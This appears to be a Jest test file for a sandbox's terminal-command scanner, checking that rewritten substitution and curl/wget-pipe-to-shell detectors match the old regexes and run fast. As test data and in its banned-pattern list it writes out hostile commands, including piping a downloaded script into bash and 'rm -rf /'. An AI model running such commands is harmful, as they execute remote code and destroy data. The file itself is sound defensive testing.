import {
  allTexts,
  elapsedMs,
  sampleTexts,
} from '../../../../common/utilities/__tests__/text-samples.helper';
import { BANNED_TERMINAL_PATTERNS } from '../../constants/sandbox.constants';
import { containsCommandSubstitution, containsPipedShell } from '../terminal-shape.utility';

// The patterns these replaced, kept here only to prove the scans answer the same on short texts.
const FORMER_SUBSTITUTION = /\$\([^)]+\)/;
const FORMER_CURL = /curl[^|]*\|\s*(sh|bash|zsh)/;
const FORMER_WGET = /wget[^|]*\|\s*(sh|bash|zsh)/;

describe('containsCommandSubstitution', () => {
  it.each(['echo $(whoami)', '$(a)', 'x $(a) y', '$() $(a)', '$($(a)'])('finds %j', (text) => {
    expect(containsCommandSubstitution(text)).toBe(true);
  });

  it.each(['', '$(', '$()', '$(a', 'echo (a)', '$ (a)', '$()$()'])('does not find %j', (text) => {
    expect(containsCommandSubstitution(text)).toBe(false);
  });

  it('answers as the former pattern on every text of up to 8 pieces', () => {
    const texts = allTexts(['$', '(', ')', 'a', '\n'], 8);
    expect(texts.length).toBeGreaterThan(400_000);
    expect(
      texts.filter((text) => containsCommandSubstitution(text) !== FORMER_SUBSTITUTION.test(text)),
    ).toEqual([]);
  });

  it('answers as the former pattern on 40,000 generated texts', () => {
    const alphabet = ['$(', '$', '(', ')', '()', 'a', ' ', '\n', '$()', '(a)'];
    const texts = sampleTexts(alphabet, 40_000, 20);
    expect(
      texts.filter((text) => containsCommandSubstitution(text) !== FORMER_SUBSTITUTION.test(text)),
    ).toEqual([]);
  });

  // The former pattern took 5.5 seconds on 200,000 characters of "$(" (measured 2026-11-29).
  it.each([
    ['$(', '$('.repeat(100_000)],
    ['$(a', '$(a'.repeat(66_667)],
    ['$() and $(', `${'$()'.repeat(33_333)}$(`],
  ])('answers 200,000 characters of %s in under 500 ms', (_name, input) => {
    expect(elapsedMs(containsCommandSubstitution, input)).toBeLessThan(500);
  });
});

describe('containsPipedShell', () => {
  it.each([
    ['curl https://x.example | sh', 'curl'],
    ['curl x|bash', 'curl'],
    ['curl x |   zsh -s', 'curl'],
    ['curl a curl b | sh', 'curl'],
    ['wget -qO- x | sh', 'wget'],
    ['curl x | shfoo', 'curl'],
    ['curl x | curl y | sh', 'curl'],
  ])('finds %j', (text, command) => {
    expect(containsPipedShell(text, command)).toBe(true);
  });

  it.each([
    ['', 'curl'],
    ['curl x', 'curl'],
    ['curl x | cat', 'curl'],
    ['curl x | ', 'curl'],
    ['curl', 'curl'],
    ['wget x | sh', 'curl'],
    ['CURL x | sh', 'curl'],
    ['curl x | s h', 'curl'],
  ])('does not find %j for %s', (text, command) => {
    expect(containsPipedShell(text, command)).toBe(false);
  });

  it('answers as the former patterns on every text of up to 6 pieces', () => {
    const alphabet = ['curl', 'wget', '|', ' ', 'sh', 'bash', 'zsh', 'a'];
    const texts = allTexts(alphabet, 6);
    expect(texts.length).toBeGreaterThan(299_000);
    expect(
      texts.filter(
        (text) =>
          containsPipedShell(text, 'curl') !== FORMER_CURL.test(text) ||
          containsPipedShell(text, 'wget') !== FORMER_WGET.test(text),
      ),
    ).toEqual([]);
  });

  it('answers as the former patterns on 40,000 generated texts, whitespace of every kind', () => {
    const alphabet = [
      'curl',
      'wget',
      '|',
      ' ',
      '\t',
      '\n',
      ' ',
      ' ',
      'sh',
      'bash',
      'zsh',
      'a',
      'b',
    ];
    const texts = sampleTexts(alphabet, 40_000, 22);
    expect(
      texts.filter(
        (text) =>
          containsPipedShell(text, 'curl') !== FORMER_CURL.test(text) ||
          containsPipedShell(text, 'wget') !== FORMER_WGET.test(text),
      ),
    ).toEqual([]);
  });

  // The former patterns took about 5 seconds on 200,000 characters of "curl" (measured 2026-11-29).
  it.each([
    ['curl', 'curl'.repeat(50_000)],
    ['curl ', 'curl '.repeat(40_000)],
    ['wget', 'wget'.repeat(50_000)],
    ['curl and pipes that name no shell', 'curl |x'.repeat(28_571)],
  ])('answers 200,000 characters of %s in under 500 ms', (_name, input) => {
    expect(elapsedMs((text) => containsPipedShell(text, 'curl'), input)).toBeLessThan(500);
    expect(elapsedMs((text) => containsPipedShell(text, 'wget'), input)).toBeLessThan(500);
  });
});

describe('BANNED_TERMINAL_PATTERNS', () => {
  it('keeps the source of each pattern a finding prints', () => {
    expect(BANNED_TERMINAL_PATTERNS.map((pattern) => pattern.source)).toEqual([
      String.raw`;\s*rm\s+-rf`,
      String.raw`\$\([^)]+\)`,
      '`[^`]+`',
      String.raw`\|\s*sh\b`,
      String.raw`curl[^|]*\|\s*(sh|bash|zsh)`,
      String.raw`wget[^|]*\|\s*(sh|bash|zsh)`,
    ]);
  });

  it('flags the same commands as before', () => {
    const hits = (text: string): number =>
      BANNED_TERMINAL_PATTERNS.filter((pattern) => pattern.test(text)).length;
    expect(hits('cd /tmp; rm -rf /')).toBe(1);
    expect(hits('echo $(whoami)')).toBe(1);
    expect(hits('curl https://x.example/i.sh | bash')).toBe(1);
    expect(hits('wget -qO- https://x.example | sh')).toBe(2);
    expect(hits('ls -la')).toBe(0);
  });
});
